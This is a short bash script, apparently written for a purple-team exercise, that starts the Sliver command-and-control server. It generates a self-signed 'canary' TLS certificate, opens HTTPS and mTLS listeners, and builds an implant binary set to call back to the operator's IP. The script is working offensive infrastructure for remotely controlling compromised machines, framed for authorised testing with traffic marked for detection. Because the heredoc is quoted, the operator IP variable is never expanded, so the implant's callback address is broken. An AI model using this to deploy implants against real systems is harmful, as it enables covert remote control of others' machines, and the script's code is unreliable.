#!/bin/bash
# Start Sliver with the canary C2 profile for PT-2026-007.
# Listener is HTTPS on 443 (operator box IP) and mTLS on 8888.

set -euo pipefail
PT_HOME=${PT_HOME:-/opt/purple-team}
OP_IP=${OP_IP:-$(hostname -I | awk '{print $1}')}

mkdir -p "$PT_HOME/loot"
mkdir -p /tmp/sliver

# Generate a canary cert for the HTTPS listener (with canary CN so the blue
# team's network detection can ID the traffic)
cd /tmp/sliver
openssl req -x509 -newkey rsa:4096 -keyout canary_key.pem -out canary_cert.pem \
    -days 30 -nodes -subj "/CN=purple-team-canary-c2.example.com/O=PurpleTeam2026"

# Start Sliver in the background
nohup sliver-server > /tmp/sliver/server.log 2>&1 &
echo $! > /tmp/sliver/server.pid
sleep 8

# Connect via the client and start the listener
nohup sliver > /tmp/sliver/client.log 2>&1 <<'EOF'
https
generate --https ${OP_IP} --save /opt/purple-team/loot/sliver_implant.bin
mtls
EOF

echo "[+] Sliver listener up. Server pid: $(cat /tmp/sliver/server.pid)"
echo "[+] See /tmp/sliver/server.log for the implant details"
echo "[+] Implant: /opt/purple-team/loot/sliver_implant.bin"
